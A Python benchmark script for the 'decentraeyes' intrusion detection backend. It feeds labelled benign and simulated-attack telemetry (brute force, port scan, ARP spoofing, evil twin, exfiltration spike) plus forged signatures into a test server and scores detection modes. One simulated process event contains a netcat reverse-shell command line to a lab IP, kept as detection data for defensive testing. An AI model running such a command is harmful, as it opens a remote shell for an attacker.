"""Self-contained isolated laboratory evaluation & detection benchmark runner."""

from __future__ import annotations

import json
import tempfile
import time
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Any
from uuid import uuid4

from fastapi.testclient import TestClient

from decentraeyes.agents.base import BaseAgent
from decentraeyes.backend.app import create_app
from decentraeyes.backend.auth import hash_password
from decentraeyes.backend.database import DatabaseManager, UserRow
from decentraeyes.common.config import Settings
from decentraeyes.common.crypto import generate_ed25519_keypair, sign_event
from decentraeyes.common.schemas import (
    AgentRegistrationRequest,
    AgentType,
    ApprovedAPCreate,
    EvaluationMetrics,
    Severity,
    TelemetryEvent,
    UserRole,
)


@dataclass(slots=True)
class LabelledScenarioEvent:
    event: TelemetryEvent
    is_attack: bool
    scenario_name: str
    signer_private_key: str


def _compute_metrics(
    mode: str,
    y_true: list[bool],
    y_pred: list[bool],
    delays_ms: list[float],
    integrity_rejection_rate: float,
) -> EvaluationMetrics:
    tp = sum(1 for t, p in zip(y_true, y_pred) if t and p)
    fp = sum(1 for t, p in zip(y_true, y_pred) if not t and p)
    tn = sum(1 for t, p in zip(y_true, y_pred) if not t and not p)
    fn = sum(1 for t, p in zip(y_true, y_pred) if t and not p)

    recall = tp / (tp + fn) if (tp + fn) > 0 else 0.0
    fpr = fp / (fp + tn) if (fp + tn) > 0 else 0.0
    precision = tp / (tp + fp) if (tp + fp) > 0 else 0.0
    f1 = (2 * precision * recall / (precision + recall)) if (precision + recall) > 0 else 0.0
    avg_delay = sum(delays_ms) / len(delays_ms) if delays_ms else 0.0
    return EvaluationMetrics(
        mode=mode,
        true_positives=tp,
        false_positives=fp,
        true_negatives=tn,
        false_negatives=fn,
        recall=round(recall, 4),
        false_positive_rate=round(fpr, 4),
        precision=round(precision, 4),
        f1_score=round(f1, 4),
        avg_detection_delay_ms=round(avg_delay, 2),
        integrity_rejection_rate=round(integrity_rejection_rate, 4),
    )


def run_controlled_evaluation() -> dict[str, Any]:
    """Run controlled lab evaluation comparing rules_only, ml_only, and hybrid modes."""
    results_by_mode: dict[str, dict[str, Any]] = {}
    integrity_rate = 0.0
    offline_recovered = 0
    agent_resources: dict[str, float] = {}

    for mode in ("rules_only", "ml_only", "hybrid"):
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            cfg = Settings(
                database_url=f"sqlite:///{tmp / 'eval.db'}",
                jwt_secret="eval-secret-key",
                detection_mode=mode,
            )
            dbm = DatabaseManager(cfg.database_url)
            app = create_app(settings=cfg, db_manager=dbm)
            with dbm.SessionLocal() as s:
                s.add(
                    UserRow(
                        user_id=str(uuid4()),
                        username="eval-admin",
                        password_hash=hash_password("EvalPass123!"),
                        role=UserRole.ADMIN.value,
                    )
                )
                s.commit()

            with TestClient(app) as client:
                tok = client.post(
                    "/api/v1/auth/login",
                    json={"username": "eval-admin", "password": "EvalPass123!"},
                ).json()["access_token"]
                headers = {"Authorization": f"Bearer {tok}"}

                # Register approved corporate AP
                client.post(
                    "/api/v1/wireless/approved-aps",
                    json=ApprovedAPCreate(
                        ssid="LabCorp-WiFi",
                        bssid="AA:BB:CC:11:22:33",
                        encryption="WPA2-PSK",
                        channel=6,
                    ).model_dump(),
                    headers=headers,
                )

                linux_keys = generate_ed25519_keypair()
                net_keys = generate_ed25519_keypair()
                wifi_keys = generate_ed25519_keypair()

                for aid, atype, kpair in [
                    ("eval-linux-1", AgentType.ENDPOINT_LINUX, linux_keys),
                    ("eval-net-1", AgentType.NETWORK_COLLECTOR, net_keys),
                    ("eval-wifi-1", AgentType.WIRELESS_SENSOR, wifi_keys),
                ]:
                    client.post(
                        "/api/v1/agents/register",
                        json=AgentRegistrationRequest(
                            agent_id=aid,
                            hostname=aid,
                            os_name="Ubuntu 24.04",
                            agent_type=atype,
                            public_key_pem=kpair.public_key_pem,
                        ).model_dump(mode="json"),
                        headers=headers,
                    )

                scenarios: list[LabelledScenarioEvent] = []
                # 12 benign baseline events (host metrics, normal logins, normal flows, approved AP)
                for i in range(6):
                    scenarios.append(
                        LabelledScenarioEvent(
                            event=TelemetryEvent(
                                agent_id="eval-linux-1",
                                device_id="eval-linux-1",
                                source_type=AgentType.ENDPOINT_LINUX,
                                event_type="host_metrics",
                                payload={"cpu_percent": 18.0 + i, "memory_percent": 38.0},
                            ),
                            is_attack=False,
                            scenario_name="benign_host_metrics",
                            signer_private_key=linux_keys.private_key_pem,
                        )
                    )
                for i in range(4):
                    scenarios.append(
                        LabelledScenarioEvent(
                            event=TelemetryEvent(
                                agent_id="eval-net-1",
                                device_id="eval-net-1",
                                source_type=AgentType.NETWORK_COLLECTOR,
                                event_type="net_flow_summary",
                                source_ip="10.0.1.25",
                                destination_ip="10.0.1.10",
                                payload={
                                    "bytes_total": 1800 + i * 100,
                                    "packet_count": 14,
                                    "unique_dst_ports": 1,
                                    "duration_sec": 1.2,
                                },
                            ),
                            is_attack=False,
                            scenario_name="benign_flow",
                            signer_private_key=net_keys.private_key_pem,
                        )
                    )
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-wifi-1",
                            device_id="eval-wifi-1",
                            source_type=AgentType.WIRELESS_SENSOR,
                            event_type="wifi_ap_observed",
                            bssid="AA:BB:CC:11:22:33",
                            ssid="LabCorp-WiFi",
                            payload={
                                "bssid": "AA:BB:CC:11:22:33",
                                "ssid": "LabCorp-WiFi",
                                "encryption": "WPA2-PSK",
                                "deauth_count": 0,
                            },
                        ),
                        is_attack=False,
                        scenario_name="benign_ap",
                        signer_private_key=wifi_keys.private_key_pem,
                    )
                )

                # Simulated attack 1: SSH Brute force (6 failed logins -> final events trigger detection)
                for i in range(6):
                    scenarios.append(
                        LabelledScenarioEvent(
                            event=TelemetryEvent(
                                agent_id="eval-linux-1",
                                device_id="eval-linux-1",
                                source_type=AgentType.ENDPOINT_LINUX,
                                event_type="auth_login_failed",
                                source_ip="192.168.56.99",
                                username="admin",
                                payload={"service": "sshd"},
                            ),
                            is_attack=(i >= 4),
                            scenario_name="brute_force_ssh",
                            signer_private_key=linux_keys.private_key_pem,
                        )
                    )

                # Simulated attack 2: Port scan
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-net-1",
                            device_id="eval-net-1",
                            source_type=AgentType.NETWORK_COLLECTOR,
                            event_type="net_port_scan",
                            source_ip="192.168.56.99",
                            payload={"source_ip": "192.168.56.99", "unique_dst_ports": 64, "bytes_total": 16000, "packet_count": 200},
                        ),
                        is_attack=True,
                        scenario_name="port_scan",
                        signer_private_key=net_keys.private_key_pem,
                    )
                )

                # Simulated attack 3: ARP Spoofing
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-net-1",
                            device_id="eval-net-1",
                            source_type=AgentType.NETWORK_COLLECTOR,
                            event_type="net_arp_spoof",
                            source_ip="10.0.1.1",
                            payload={"target_ip": "10.0.1.1", "old_mac": "00:11:22:33:44:55", "new_mac": "de:ad:be:ef:00:01"},
                        ),
                        is_attack=True,
                        scenario_name="arp_spoofing",
                        signer_private_key=net_keys.private_key_pem,
                    )
                )

                # Simulated attack 4: Suspicious process + FIM change
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-linux-1",
                            device_id="eval-linux-1",
                            source_type=AgentType.ENDPOINT_LINUX,
                            event_type="process_created",
                            payload={"name": "nc", "cmdline": "nc -e /bin/sh 192.168.56.99 4444"},
                        ),
                        is_attack=True,
                        scenario_name="suspicious_process",
                        signer_private_key=linux_keys.private_key_pem,
                    )
                )
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-linux-1",
                            device_id="eval-linux-1",
                            source_type=AgentType.ENDPOINT_LINUX,
                            event_type="file_integrity_change",
                            payload={"path": "/etc/passwd", "change_type": "modified", "old_hash": "aaa", "new_hash": "bbb", "authorized": False},
                        ),
                        is_attack=True,
                        scenario_name="fim_tamper",
                        signer_private_key=linux_keys.private_key_pem,
                    )
                )

                # Simulated attack 5: Evil Twin + Deauth Flood
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-wifi-1",
                            device_id="eval-wifi-1",
                            source_type=AgentType.WIRELESS_SENSOR,
                            event_type="wifi_evil_twin",
                            bssid="DE:AD:BE:EF:99:99",
                            ssid="LabCorp-WiFi",
                            payload={"bssid": "DE:AD:BE:EF:99:99", "ssid": "LabCorp-WiFi", "encryption": "OPEN", "deauth_count": 0},
                        ),
                        is_attack=True,
                        scenario_name="evil_twin",
                        signer_private_key=wifi_keys.private_key_pem,
                    )
                )
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-wifi-1",
                            device_id="eval-wifi-1",
                            source_type=AgentType.WIRELESS_SENSOR,
                            event_type="wifi_deauth_flood",
                            bssid="AA:BB:CC:11:22:33",
                            ssid="LabCorp-WiFi",
                            payload={"bssid": "AA:BB:CC:11:22:33", "ssid": "LabCorp-WiFi", "deauth_count": 85},
                        ),
                        is_attack=True,
                        scenario_name="deauth_flood",
                        signer_private_key=wifi_keys.private_key_pem,
                    )
                )

                # Simulated attack 6: Statistical volumetric exfiltration spike
                scenarios.append(
                    LabelledScenarioEvent(
                        event=TelemetryEvent(
                            agent_id="eval-net-1",
                            device_id="eval-net-1",
                            source_type=AgentType.NETWORK_COLLECTOR,
                            event_type="net_flow_summary",
                            source_ip="10.0.1.25",
                            destination_ip="203.0.113.50",
                            payload={"bytes_total": 450000, "packet_count": 1800, "unique_dst_ports": 2, "duration_sec": 8.0},
                        ),
                        is_attack=True,
                        scenario_name="traffic_spike",
                        signer_private_key=net_keys.private_key_pem,
                    )
                )

                y_true: list[bool] = []
                y_pred: list[bool] = []
                delays_ms: list[float] = []

                for item in scenarios:
                    env = sign_event(item.event, item.signer_private_key)
                    t0 = time.perf_counter()
                    resp = client.post("/api/v1/events/ingest", json=env.model_dump(mode="json"))
                    dt_ms = (time.perf_counter() - t0) * 1000.0
                    body = resp.json()
                    detected = len(body.get("alerts_triggered", [])) > 0
                    y_true.append(item.is_attack)
                    y_pred.append(detected)
                    if item.is_attack and detected:
                        delays_ms.append(dt_ms)

                # Integrity rejection test: 3 forged/tampered events
                forged_rejected = 0
                forged_total = 3
                # 1) Tampered payload after signing
                tampered = sign_event(scenarios[0].event, linux_keys.private_key_pem)
                tampered.event.event_id = str(uuid4())
                tampered.event.payload["cpu_percent"] = 99.9
                if client.post("/api/v1/events/ingest", json=tampered.model_dump(mode="json")).status_code == 403:
                    forged_rejected += 1
                # 2) Wrong private key signature
                rogue_keys = generate_ed25519_keypair()
                bad_sig = sign_event(
                    TelemetryEvent(
                        agent_id="eval-linux-1",
                        device_id="eval-linux-1",
                        source_type=AgentType.ENDPOINT_LINUX,
                        event_type="host_metrics",
                        payload={"cpu_percent": 10.0},
                    ),
                    rogue_keys.private_key_pem,
                )
                if client.post("/api/v1/events/ingest", json=bad_sig.model_dump(mode="json")).status_code == 403:
                    forged_rejected += 1
                # 3) Unknown agent ID
                unknown = sign_event(
                    TelemetryEvent(
                        agent_id="ghost-agent",
                        device_id="ghost-agent",
                        source_type=AgentType.ENDPOINT_LINUX,
                        event_type="host_metrics",
                        payload={"cpu_percent": 10.0},
                    ),
                    rogue_keys.private_key_pem,
                )
                if client.post("/api/v1/events/ingest", json=unknown.model_dump(mode="json")).status_code == 403:
                    forged_rejected += 1

                integrity_rate = forged_rejected / forged_total

                # Offline queue recovery & agent resource check in hybrid mode
                if mode == "hybrid":
                    agent = BaseAgent(
                        agent_id="eval-linux-1",
                        agent_type=AgentType.ENDPOINT_LINUX,
                        backend_url="http://testserver",
                        private_key_path=tmp / "offline_agent.pem",
                        queue_db_path=tmp / "offline_queue.db",
                        http_client=client,
                    )
                    # Override keypair to match registered linux_keys for valid delivery
                    agent.keypair = linux_keys
                    # Enqueue while offline (simulate queue directly)
                    for k in range(3):
                        ev = agent.build_event("host_metrics", {"cpu_percent": 20.0 + k})
                        agent.queue.enqueue(agent.sign(ev))
                    offline_recovered = agent.flush_queue()
                    agent_resources = agent.get_resource_usage()
                    agent.close()

                metrics = _compute_metrics(mode, y_true, y_pred, delays_ms, integrity_rate)
                results_by_mode[mode] = metrics.model_dump()

    return {
        "evaluated_at": datetime.now(timezone.utc).isoformat(),
        "modes": results_by_mode,
        "integrity_rejection_rate": integrity_rate,
        "offline_events_recovered": offline_recovered,
        "agent_resource_usage": agent_resources,
    }


def main() -> None:
    report = run_controlled_evaluation()
    print(json.dumps(report, indent=2))


if __name__ == "__main__":
    main()
